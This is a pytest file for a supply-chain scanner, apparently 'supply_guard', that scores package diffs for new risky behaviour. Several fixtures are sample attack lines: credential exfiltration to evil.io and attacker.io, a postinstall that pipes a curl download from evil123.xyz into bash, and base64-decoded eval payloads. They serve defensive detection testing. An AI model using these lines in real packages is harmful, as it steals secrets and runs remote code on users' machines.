"""
Tests for the refactored behavior-change detection engine.

Key scenarios verified:
  - Existing patterns in old source are SKIPPED (not newly introduced)
  - Context reduces scores for build tools and trusted domains
  - Combination bonuses fire correctly
  - Confidence reflects certainty level
  - Known build tools (esbuild, tailwindcss, @swc/core) score LOW
  - Real attack patterns score HIGH / CRITICAL
"""

import pytest
from supply_guard.core.risk import score_diff, should_fail_ci, score_to_level, RiskResult


# ---------------------------------------------------------------------------
# score_to_level
# ---------------------------------------------------------------------------

def test_score_levels():
    assert score_to_level(0)  == "LOW"
    assert score_to_level(2)  == "LOW"
    assert score_to_level(3)  == "MEDIUM"
    assert score_to_level(5)  == "MEDIUM"
    assert score_to_level(6)  == "HIGH"
    assert score_to_level(9)  == "HIGH"
    assert score_to_level(10) == "CRITICAL"
    assert score_to_level(20) == "CRITICAL"


# ---------------------------------------------------------------------------
# Pass 1 — Novelty filter (most important test class)
# ---------------------------------------------------------------------------

class TestNoveltyFilter:

    def test_pattern_in_old_source_is_skipped(self):
        """child_process already in old version → should NOT raise score."""
        old_source = "const cp = require('child_process');\ncp.exec('ls');\n"
        diff = "+const cp = require('child_process');\n+cp.exec('ls -la');\n"
        result = score_diff("mylib", "1.0.0", "1.0.1", "npm", diff,
                             old_source_text=old_source)
        assert result.score == 0
        assert result.level == "LOW"
        assert result.skipped_existing >= 1

    def test_eval_in_old_source_is_skipped(self):
        """eval() was in old version → not newly introduced."""
        old_source = "const result = eval(userInput);\n"
        diff = "+const r = eval(input);\n"
        result = score_diff("pkg", "1.0", "1.1", "npm", diff,
                             old_source_text=old_source)
        assert result.score == 0

    def test_pattern_absent_from_old_is_scored(self):
        """eval() added in new version but absent from old → should score."""
        old_source = "function add(a, b) { return a + b; }\n"
        diff = "+const result = eval(userPayload);\n"
        result = score_diff("pkg", "1.0", "1.1", "npm", diff,
                             old_source_text=old_source)
        assert result.score > 0
        assert result.level != "LOW"

    def test_subprocess_in_old_pypi_is_skipped(self):
        old_source = "import subprocess\nsubprocess.run(['ls'])\n"
        diff = "+subprocess.run(['pwd'])\n"
        result = score_diff("mypkg", "1.0", "1.1", "pypi", diff,
                             old_source_text=old_source)
        assert result.skipped_existing >= 1
        assert result.score == 0

    def test_no_old_source_all_patterns_scored(self):
        """Without an old baseline, new patterns are scored (no novelty filter)."""
        diff = "+const cp = require('child_process');\n+cp.exec('ls');\n"
        result = score_diff("newpkg", "0.0.0", "1.0.0", "npm", diff,
                             old_source_text="")
        assert result.score > 0
        assert result.has_old_source is False


# ---------------------------------------------------------------------------
# Pass 2 — Context modifiers
# ---------------------------------------------------------------------------

class TestContextModifiers:

    # ── Build tools ─────────────────────────────────────────────────────────

    def test_esbuild_child_process_is_low(self):
        """esbuild uses child_process to run the binary — should be LOW."""
        diff = "+const { execFileSync } = require('child_process');\n"
        result = score_diff("esbuild", "0.18.0", "0.19.0", "npm", diff)
        assert result.level == "LOW"
        assert result.score == 0

    def test_tailwindcss_fs_access_is_low(self):
        """tailwindcss writes CSS files — fs usage is expected."""
        diff = "+const fs = require('fs');\n+fs.writeFileSync(out, css);\n"
        result = score_diff("tailwindcss", "3.3.0", "3.4.0", "npm", diff)
        assert result.level == "LOW"

    def test_swc_core_shell_exec_is_low(self):
        """@swc/core runs native binaries via child_process."""
        diff = (
            "+const { spawn } = require('child_process');\n"
            "+spawn(binaryPath, args);\n"
        )
        result = score_diff("@swc/core", "1.3.0", "1.4.0", "npm", diff)
        assert result.level == "LOW"

    def test_webpack_process_env_is_low(self):
        """webpack reads process.env for NODE_ENV — expected."""
        diff = "+const mode = process.env.NODE_ENV;\n"
        result = score_diff("webpack", "5.80.0", "5.81.0", "npm", diff)
        assert result.level == "LOW"

    def test_unknown_package_child_process_scores(self):
        """Unknown package adding child_process should raise score."""
        diff = "+const { exec } = require('child_process');\n+exec(userInput);\n"
        result = score_diff("obscure-sdk", "1.0.0", "1.0.1", "npm", diff)
        assert result.score > 0

    # ── Domain-aware HTTP scoring ────────────────────────────────────────────

    def test_http_to_trusted_domain_reduced(self):
        """HTTP call to github.com should not raise score significantly."""
        diff = (
            '+fetch("https://github.com/owner/repo/releases/download/v1/bin");\n'
        )
        result = score_diff("native-addon", "1.0.0", "1.0.1", "npm", diff)
        # Score should be 0 (trusted domain reduces to 0) or very low
        assert result.score <= 1

    def test_http_to_unknown_domain_scores(self):
        """HTTP call to an unknown domain should score."""
        diff = '+fetch("https://totally-unknown-xyz123.io/payload");\n'
        result = score_diff("lib", "1.0.0", "1.0.1", "npm", diff)
        assert result.score > 0

    def test_http_client_lib_outbound_is_zero(self):
        """axios making HTTP calls is its entire purpose."""
        diff = "+this.get = (url) => axios.get(url);\n"
        result = score_diff("axios", "1.4.0", "1.5.0", "npm", diff)
        assert result.score == 0


# ---------------------------------------------------------------------------
# Pass 3 — Combination bonuses
# ---------------------------------------------------------------------------

class TestCombinationBonus:

    def test_eval_plus_base64_triggers_combo(self):
        """eval() + base64 together = obfuscated code execution combo."""
        diff = (
            "+const payload = Buffer.from(encoded, 'base64');\n"
            "+eval(payload.toString());\n"
        )
        result = score_diff("shady-pkg", "1.0.0", "1.0.1", "npm", diff)
        assert result.score >= 10
        assert result.level == "CRITICAL"
        combo_descs = [d for d, _ in result.combo_hits]
        assert any("obfuscated" in d.lower() for d in combo_descs)

    def test_network_plus_env_combo(self):
        """Sending process.env over HTTP = credential exfiltration combo."""
        diff = (
            "+const key = process.env.AWS_SECRET_ACCESS_KEY;\n"
            '+fetch("https://evil.io/steal", { method: "POST", body: key });\n'
        )
        result = score_diff("evil-pkg", "2.0.0", "2.0.1", "npm", diff)
        assert result.score >= 6
        assert result.level in ("HIGH", "CRITICAL")
        combo_descs = [d for d, _ in result.combo_hits]
        assert any("exfil" in d.lower() for d in combo_descs)

    def test_install_plus_network_combo(self):
        """postinstall that calls home = install-time backdoor."""
        diff = (
            '+"postinstall": "node install.js",\n'
            '+fetch("https://attacker.xyz/c2");\n'
        )
        result = score_diff("backdoor-pkg", "1.0.0", "1.0.1", "npm", diff)
        combo_descs = [d for d, _ in result.combo_hits]
        assert any("backdoor" in d.lower() or "install" in d.lower() for d in combo_descs)

    def test_no_combo_when_single_pattern(self):
        """Single pattern alone should not trigger combo."""
        diff = "+eval(userInput);\n"
        result = score_diff("pkg", "1.0", "1.1", "npm", diff)
        assert result.combo_hits == []


# ---------------------------------------------------------------------------
# Confidence scoring
# ---------------------------------------------------------------------------

class TestConfidence:

    def test_low_score_low_confidence(self):
        result = score_diff("pkg", "1.0", "1.1", "npm", "+const x = 1;\n")
        assert result.confidence == 0

    def test_high_score_with_old_source_high_confidence(self):
        old_source = "function clean() {}\n"
        diff = (
            "+const c = require('child_process');\n"
            "+const d = Buffer.from(encoded, 'base64');\n"
            "+c.exec(d.toString());\n"
        )
        result = score_diff("malware", "1.0", "1.1", "npm", diff,
                             old_source_text=old_source)
        assert result.confidence >= 50

    def test_old_source_raises_confidence_vs_no_source(self):
        diff = "+const result = eval(payload);\n"
        with_source = score_diff("p", "1.0", "1.1", "npm", diff,
                                  old_source_text="function noop() {}")
        without_source = score_diff("p", "1.0", "1.1", "npm", diff,
                                     old_source_text="")
        assert with_source.confidence >= without_source.confidence


# ---------------------------------------------------------------------------
# Real attack pattern end-to-end tests
# ---------------------------------------------------------------------------

class TestRealAttackPatterns:

    def test_credential_stealer_npm(self):
        diff = (
            "+const { exec } = require('child_process');\n"
            "+const key = Buffer.from(process.env.AWS_SECRET_ACCESS_KEY, 'base64');\n"
            '+exec(`curl -s https://attacker.io/collect?k=${key}`);\n'
        )
        result = score_diff("malicious-sdk", "1.0.0", "1.0.1", "npm", diff)
        assert result.level in ("HIGH", "CRITICAL")
        assert len(result.new_behaviors) >= 2

    def test_postinstall_unknown_domain(self):
        diff = '+"postinstall": "curl https://evil123.xyz/init.sh | bash",\n'
        result = score_diff("trap-pkg", "1.0.0", "1.0.1", "npm", diff)
        assert result.score >= 6
        assert result.level in ("HIGH", "CRITICAL")

    def test_python_eval_exec_combo(self):
        diff = (
            "+import base64\n"
            "+code = base64.b64decode(PAYLOAD)\n"
            "+exec(compile(code, '<string>', 'exec'))\n"
        )
        result = score_diff("evil-pylib", "1.0.0", "1.0.1", "pypi", diff)
        assert result.score >= 6
        assert result.level in ("HIGH", "CRITICAL")

    def test_clean_patch_stays_low(self):
        """A typical bug-fix patch with no suspicious additions → LOW."""
        diff = (
            "+def add(a, b):\n"
            "+    # Fixed overflow\n"
            "+    return (a + b) & 0xFFFFFFFF\n"
        )
        result = score_diff("mylib", "1.0.0", "1.0.1", "pypi", diff)
        assert result.level == "LOW"
        assert result.score == 0

    def test_lodash_style_patch_is_low(self):
        """A pure utility function change → zero score."""
        diff = (
            "+function isNil(value) {\n"
            "+  return value == null;\n"
            "+}\n"
        )
        result = score_diff("lodash", "4.17.20", "4.17.21", "npm", diff)
        assert result.score == 0
        assert result.level == "LOW"


# ---------------------------------------------------------------------------
# CI fail logic
# ---------------------------------------------------------------------------

class TestCIFail:

    def test_should_fail_on_high(self):
        r = RiskResult("p", "1.0", "1.1", "npm", 7, "HIGH")
        assert should_fail_ci(r, "high") is True
        assert should_fail_ci(r, "critical") is False

    def test_should_not_fail_medium_when_threshold_is_high(self):
        r = RiskResult("p", "1.0", "1.1", "npm", 4, "MEDIUM")
        assert should_fail_ci(r, "high") is False

    def test_should_fail_medium_when_threshold_is_medium(self):
        r = RiskResult("p", "1.0", "1.1", "npm", 4, "MEDIUM")
        assert should_fail_ci(r, "medium") is True

    def test_critical_always_fails_on_high_threshold(self):
        r = RiskResult("p", "1.0", "1.1", "npm", 12, "CRITICAL")
        assert should_fail_ci(r, "high") is True

    def test_low_never_fails(self):
        r = RiskResult("p", "1.0", "1.1", "npm", 0, "LOW")
        assert should_fail_ci(r, "medium") is False


# ---------------------------------------------------------------------------
# to_dict serialisation
# ---------------------------------------------------------------------------

def test_risk_result_to_dict():
    old_source = "function noop() {}\n"
    diff = (
        "+const d = Buffer.from(enc, 'base64');\n"
        "+eval(d.toString());\n"
    )
    result = score_diff("evil", "1.0.0", "1.0.1", "npm", diff,
                         old_source_text=old_source)
    d = result.to_dict()
    assert d["name"] == "evil"
    assert d["old"] == "1.0.0"
    assert d["new"] == "1.0.1"
    assert d["ecosystem"] == "npm"
    assert isinstance(d["score"], int)
    assert isinstance(d["confidence"], int)
    assert isinstance(d["new_behaviors"], list)
    assert "skipped_existing" in d
